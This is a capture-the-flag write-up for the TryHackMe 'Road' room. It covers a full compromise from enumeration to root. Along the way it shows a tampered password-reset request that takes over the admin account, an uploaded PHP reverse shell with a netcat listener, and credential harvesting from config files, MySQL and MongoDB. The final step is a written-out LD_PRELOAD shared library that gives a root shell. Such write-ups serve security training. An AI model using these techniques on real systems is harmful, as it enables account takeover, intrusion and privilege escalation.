# TryHackMe - Road

* **Platform:** TryHackMe
* **Room:** Road
* **Difficulty:** Medium
* **Tools Used:** Nmap, Gobuster, Burp Suite, cURL, Netcat, MySQL, MongoDB, SSH

## TL;DR Summary

```text
Port Enumeration
        ↓
Merchant Portal Discovery
        ↓
Password Reset Parameter Tampering
        ↓
Administrator Account Takeover
        ↓
Unrestricted PHP Upload
        ↓
www-data Shell
        ↓
MongoDB Credential Recovery
        ↓
SSH as webdeveloper
        ↓
LD_PRELOAD Sudo Abuse
        ↓
Root
```

## Enumeration

I started with a full service scan.

```bash
export ip=10.10.10.10
nmap -Pn -sC -sV -p- $ip

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH
80/tcp open  http    Apache httpd
```

I added the hostname to my hosts file and enumerated the web server.

```bash
echo "$ip target.thm" | sudo tee -a /etc/hosts

gobuster dir -u http://target.thm -w /usr/share/wordlists/dirb/common.txt -x php,txt,js

/assets              (Status: 301)
/phpMyAdmin          (Status: 301)
/v2                  (Status: 301)
/server-status       (Status: 403)
```

The `/v2` directory contained the merchant portal.

```bash
gobuster dir -u http://target.thm/v2/ -w /usr/share/wordlists/dirb/common.txt -x php,txt,js

/admin                (Status: 301)
/lostpassword.php     (Status: 200)
/profile.php          (Status: 302)
/index.php            (Status: 302)
```

## Analysis

### Merchant Account

The portal allowed users to register. I created a normal account and logged in.

```bash
curl -s -X POST http://target.thm/v2/admin/reg.php -d "username=test@test.com&password=********************************"

Registration successful
```

The dashboard contained a password reset function. I captured the request in Burp Suite.

```bash
POST /v2/lostpassword.php HTTP/1.1
Host: target.thm
Content-Type: multipart/form-data

uname=test@test.com
npass=********************************
cpass=********************************
send=Submit
```

The request trusted the `uname` parameter. I changed it to the administrator email while keeping my chosen password.

```bash
POST /v2/lostpassword.php HTTP/1.1
Host: target.thm
Content-Type: multipart/form-data

uname=admin@sky.thm
npass=********************************
cpass=********************************
send=Submit
```

The application reported success even though I had no authorization to reset the administrator account.

```bash
Password updated successfully
```

I logged in as the administrator with the new password.

```bash
curl -s -X POST http://target.thm/v2/admin/login.php -d "username=admin@sky.thm&password=********************************"

Login successful
Role: administrator
```

### File Upload

The administrator profile contained an image upload feature. The page source disclosed the upload directory.

```bash
curl -s http://target.thm/v2/profile.php | grep -i profileimages

<!-- /v2/profileimages/ -->
```

The upload endpoint did not restrict file extensions. I prepared a PHP reverse shell and uploaded it through the administrator profile.

```bash
curl -s -b "PHPSESSID=********************************" -F "file=@php-reverse-shell.php" http://target.thm/v2/profile.php

Image saved successfully
```

The uploaded file was available under `/v2/profileimages/`.

## Exploitation

### Initial Shell

I started a listener and opened the uploaded PHP file.

```bash
nc -lvnp 4444

listening on [any] 4444 ...
```

```bash
curl http://target.thm/v2/profileimages/php-reverse-shell.php

Connection received on 10.10.10.10 49698
www-data@sky:/var/www/html$ whoami
www-data
```

I upgraded the shell to a usable TTY.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
www-data@sky:/var/www/html$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

I located the user flag and application configuration files.

```bash
cat /home/webdeveloper/user.txt
********************************

grep -R "mysqli_connect\|password" /var/www/html 2>/dev/null

$con = mysqli_connect('localhost','root','********************************');
$db = mysqli_select_db($con, 'SKY');
```

### Database Enumeration

I used the database credentials found in the web application to access MySQL.

```bash
mysql -u root -p'********************************'

mysql> SHOW DATABASES;
SKY
information_schema
mysql
performance_schema
sys

mysql> USE SKY;
mysql> SHOW TABLES;
Users

mysql> SELECT * FROM Users;
2 | admin@sky.thm | ********************************
7 | test@test.com | ********************************
```

The MySQL database did not contain the target Linux user's password, so I searched for MongoDB tools and data.

```bash
find / -type f \( -iname '*mongo*' -o -iname '*backup*' \) 2>/dev/null

/usr/bin/mongodump
/usr/bin/mongoexport
/usr/bin/mongorestore
/var/backups/mongodb
```

I connected to MongoDB and enumerated the backup database.

```bash
mongo

> show dbs
admin
backup
config
local

> use backup
> show collections
collection
user

> db.user.find()
{ "Month" : "Feb", "Profit" : "25000" }
{ "Month" : "March", "Profit" : "5000" }
{ "Name" : "webdeveloper", "Pass" : "********************************" }
```

The MongoDB backup contained the password for `webdeveloper`.

## Privilege Escalation

### SSH as webdeveloper

I used the recovered password to connect over SSH.

```bash
ssh webdeveloper@target.thm

webdeveloper@sky:~$ whoami
webdeveloper
```

I checked the user's sudo permissions.

```bash
sudo -l

Matching Defaults entries for webdeveloper on sky:
    env_keep+=LD_PRELOAD

User webdeveloper may run the following commands on sky:
    (ALL : ALL) NOPASSWD: /usr/bin/sky_backup_utility
```

The backup utility was owned by root and dynamically linked.

```bash
ls -l /usr/bin/sky_backup_utility
-rwxr-xr-x 1 root root 16704 /usr/bin/sky_backup_utility

file /usr/bin/sky_backup_utility
ELF 64-bit LSB shared object, x86-64, dynamically linked
```

The sudo configuration preserved `LD_PRELOAD`, allowing a custom shared library to be loaded into the root process.

### LD_PRELOAD Escalation

I created a shared library that changes the process UID and GID to root and starts a shell.

```bash
cd /tmp

cat > shell.c <<'C'
#include <unistd.h>
#include <stdlib.h>

void _init(void) {
    setgid(0);
    setuid(0);
    system("/bin/bash -p");
}
C

gcc -fPIC -shared -o shell.so shell.c -nostartfiles
```

I executed the backup utility with the malicious library.

```bash
sudo LD_PRELOAD=/tmp/shell.so /usr/bin/sky_backup_utility

root@sky:/tmp# whoami
root

root@sky:/tmp# id
uid=0(root) gid=0(root) groups=0(root)
```

Finally, I read the root flag.

```bash
cat /root/root.txt
********************************
```

## What We Learned

* Hidden directories and files often expose the real application entry points.
* Password reset endpoints must verify that the requester owns the target account.
* Administrator-only upload features must validate file type and content on the server.
* Application source files can expose database credentials.
* Backup databases may contain credentials that are not present in the primary database.
* Sudo rules must not preserve dangerous environment variables such as `LD_PRELOAD`.
* A root-executable binary combined with preserved `LD_PRELOAD` can provide immediate root access.
